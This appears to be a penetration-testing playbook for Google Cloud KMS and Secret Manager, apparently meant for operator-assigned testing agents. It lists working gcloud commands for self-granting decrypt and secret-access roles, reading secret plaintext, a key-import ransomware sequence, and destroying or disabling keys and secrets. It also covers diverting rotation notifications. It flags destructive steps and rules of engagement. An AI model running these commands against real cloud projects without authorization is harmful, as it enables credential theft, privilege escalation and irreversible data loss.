
# Cloud GCP KMS & Secret Manager

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific: many
techniques are irreversible/noisy (creating SA keys, rewriting IAM at project/
folder/org scope, disabling Org Policy guardrails, destroying KMS/Secret versions,
DWD impersonation) — note exact rollback. Cloud Audit Logs record Admin Activity
by default and can't be disabled for most services — assume everything mutating is
attributable; read-only enum and `testIamPermissions` first.

## Scope

- **Crypto / secrets / delegation** — KMS (`cryptoKeys.setIamPolicy`, useToDecrypt/Encrypt/Sign/Verify, import-key ransomware, CMEK decrypt delegation), Secret Manager (`setIamPolicy`, `versions.access`, destroy/disable, rotation tampering), domain-wide delegation (JWT-assertion Workspace-user impersonation).

## KMS

Cloud KMS keys are organized in key rings; IAM roles can be granted at key,
key ring, project, folder, or org scope, all inherited downward.

```bash
gcloud kms keyrings list --location=global
gcloud kms keyrings get-iam-policy <KEYRING> --location=<LOCATION>
gcloud kms keys list --keyring=<KEYRING> --location=<LOCATION>
gcloud kms keys get-iam-policy <KEY> --keyring=<KEYRING> --location=<LOCATION>
```

**CMEK note**: when Cloud Storage objects are encrypted with a
customer-managed key, decrypt/encrypt calls to KMS are made by the
**project's Cloud Storage service agent**
(`service-${BUCKET_PROJECT_NUMBER}@gs-project-accounts.iam.gserviceaccount.com`),
not the end user — the requester only needs `storage.objects.get`, not a
direct KMS grant. To gate access to CMEK-encrypted data, the KMS binding to
manipulate is the one on that service agent, not on the end user.

### Privilege escalation

**`cloudkms.cryptoKeyVersions.useToDecrypt`** — direct decrypt with a key
you have this over:

```bash
gcloud kms decrypt --location=<LOC> --keyring=<KEYRING> --key=<KEY> \
  --ciphertext-file=<in> --plaintext-file=<out>
```

**`cloudkms.cryptoKeys.setIamPolicy`** — grant yourself decrypt access:

```bash
gcloud kms keys add-iam-policy-binding <KEY> --location <LOC> --keyring <KEYRING> \
  --member <MEMBER> --role roles/cloudkms.cryptoKeyDecrypter
```

**`cloudkms.cryptoKeyVersions.useToDecryptViaDelegation`** — grants decrypt
via an integrated Google Cloud service acting on behalf of another
principal; set up with a custom role and project-level binding when the
predefined `roles/cloudkms.cryptoKeyDecrypterViaDelegation` is too broad.

### Post-exploitation — ransomware and disruption patterns

Flag all of these before running — they are destructive and may be
irreversible against production data.

**KMS ransomware (import-and-replace)**: GCP has no per-key resource
policy to lock out the owning account directly (unlike AWS `PutKeyPolicy`),
but the same outcome is reachable by importing attacker-controlled key
material as a new key version, making it primary, re-encrypting data with
it, then destroying the old version — only the attacker (holding the
imported material) can then decrypt:

```bash
gcloud kms import-jobs create <job> --location <LOC> --keyring <KEYRING> \
  --import-method rsa-oaep-3072-sha1-aes-256 --protection-level software
gcloud kms keys versions import --import-job <job> --location <LOC> --keyring <KEYRING> \
  --key <KEY> --algorithm google-symmetric-encryption --target-key-file <material.bin>
gcloud kms keys update --location <LOC> --keyring <KEYRING> --key <KEY> --primary-version <N>
gcloud kms keys versions disable  <OLD_VERSION> --location <LOC> --keyring <KEYRING> --key <KEY>
gcloud kms keys versions destroy  --location <LOC> --keyring <KEYRING> --key <KEY> --version <OLD_VERSION>
```

**`cloudkms.cryptoKeyVersions.destroy`** — schedule a key version for
destruction (default 30-day window, org-policy-configurable); disable first
where policy requires it.

**`cloudkms.cryptoKeyVersions.restore`** — cancel a scheduled destruction
(recovery primitive; the restored version lands `DISABLED`, needs a
follow-up `update` to re-enable).

**`cloudkms.cryptoKeyVersions.useToEncrypt`/`useToSign`/`useToVerify`** —
same shape as `useToDecrypt` but for the other cryptographic operations;
`useToSign` on a signing key can forge signatures anything downstream
trusts without ever exposing the private key material.

## Secret Manager

```bash
gcloud secrets list
gcloud secrets get-iam-policy <secret_name>
gcloud secrets versions list <secret_name>
gcloud secrets versions access 1 --secret="<secret_name>"
```

Secrets are encrypted by default with Google-managed keys, or optionally a
customer-managed KMS key — if the latter, reading also requires `Decrypt`
on that key (see KMS above).

### Privilege escalation / direct access

**`secretmanager.versions.access`** — direct read of a secret version's
plaintext; impact depends entirely on what the secret contains.

**`secretmanager.secrets.setIamPolicy`** — grant yourself
`roles/secretmanager.secretAccessor` on a secret you don't otherwise have
read access to:

```bash
gcloud secrets add-iam-policy-binding <secret> \
  --member="serviceAccount:<sa>@${PROJECT_ID}.iam.gserviceaccount.com" \
  --role="roles/secretmanager.secretAccessor"
```

### Post-exploitation — destructive operations (flag before running)

```bash
gcloud secrets versions destroy <VERSION> --secret="<SECRET>" --project=<PROJECT_ID>   # irrecoverable
gcloud secrets versions disable <VERSION> --secret="<SECRET>" --project=<PROJECT_ID>   # reversible DoS
gcloud secrets delete <SECRET_NAME> --project=<PROJECT_ID>                             # irreversible, all versions
gcloud secrets update <SECRET_NAME> --project=<PROJECT_ID> --rotation-period=<DURATION> # rotation tampering
```

**Rotation misuse**: an identity with `secretmanager.secrets.update` can
stop or slow rotation, or redirect `SECRET_ROTATE` Pub/Sub notifications to
an attacker-controlled topic — durable, low-visibility tampering with a
credential-hygiene control rather than the secret itself.

## Next steps

- Sibling surfaces → `references/identity-oauth.md`, `references/iam-privesc-orgpolicy.md`
- Broader cross-service chaining: see `references/iam-privesc-orgpolicy.md`'s Next steps.
